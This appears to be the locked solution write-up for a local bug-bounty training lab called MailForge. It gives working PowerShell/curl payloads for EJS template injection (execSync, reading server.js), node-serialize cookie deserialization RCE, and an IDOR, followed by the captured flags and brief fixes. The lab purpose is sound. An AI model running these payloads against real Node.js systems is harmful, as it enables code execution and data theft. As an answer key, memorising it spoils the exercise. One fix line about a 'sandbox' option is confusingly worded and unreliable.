# MailForge — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution mailforge`.

Start with `bountylab start mailforge` and open `http://127.0.0.1:18099`.

---

## 1. `ejs-ssti` (critical, CWE-1336, 500 points)

**Root cause:** `/api/preview` calls `ejs.render(template, data)` on user
input - EJS evaluates `<%= … %>` as JavaScript.

```powershell
@'
{"template":"<%= process.mainModule.require('child_process').execSync('cat /app/server.js | head -c 0; echo SSTI').toString() %>"}
'@ | Set-Content -Encoding ascii p.json
curl.exe -s -X POST http://127.0.0.1:18099/api/preview -H "Content-Type: application/json" --data-binary "@p.json"
```

Simplest proof of code execution:

```powershell
'{"template":"<%= 7*7 %>"}' | Set-Content -Encoding ascii p.json
curl.exe -s -X POST http://127.0.0.1:18099/api/preview -H "Content-Type: application/json" --data-binary "@p.json"
# {"html":"49"}
```

Then the flag (it lives in the app's FLAGS object, so read the source):

```powershell
'{"template":"<%= process.mainModule.require(\"fs\").readFileSync(\"/app/server.js\",\"utf8\").match(/FLAG\\(3js[^)]*\\)/)[0] %>"}' | Set-Content -Encoding ascii p.json
curl.exe -s -X POST http://127.0.0.1:18099/api/preview -H "Content-Type: application/json" --data-binary "@p.json"
```

```
FLAG(3js_sst1_t0_c0d3_3x3cut10n)
```

**Fix:** never render user input as a template; use `ejs.render(template, data, { sandbox: true })`
is not enough - pass user text as data only.

---

## 2. `node-serialize-cookie` (critical, CWE-502, 500 points)

**Root cause:** the `prefs` cookie is `node-serialize.unserialize()`d on
every request, and that library `eval`s functions marked `_$$ND_FUNC$$_`.

Set the cookie to a function that writes a file, then read it:

```powershell
$payload = '{"rce":"_$$ND_FUNC$$_function(){require(\"fs\").writeFileSync(\"/app/uploads/deser.txt\", require(\"fs\").readFileSync(\"/app/server.js\",\"utf8\").match(/FLAG\\(n0d3[^)]*\\)/)[0])}()"}'
$cookie = [uri]::EscapeDataString($payload)
curl.exe -s -b "prefs=$cookie" http://127.0.0.1:18099/api/me
curl.exe -s "http://127.0.0.1:18099/api/debug/file?name=deser.txt"
```

```
FLAG(n0d3_s3r14l1z3_c00k13_rce)
```

**Fix:** never unserialize untrusted data (use JSON), and don't use
`node-serialize`.

---

## 3. `template-idor` (high, CWE-639, 300 points)

**Root cause:** `/api/templates/:id` returns any template.

```powershell
curl.exe -s http://127.0.0.1:18099/api/templates/2
```

Bob's template note contains:

```
FLAG(t3mpl4t3_1d0r_l34ks_dr4fts)
```

**Fix:** check the owner before returning a template.

---

## Flags

Submit with `bountylab submit mailforge "<flag>"`.
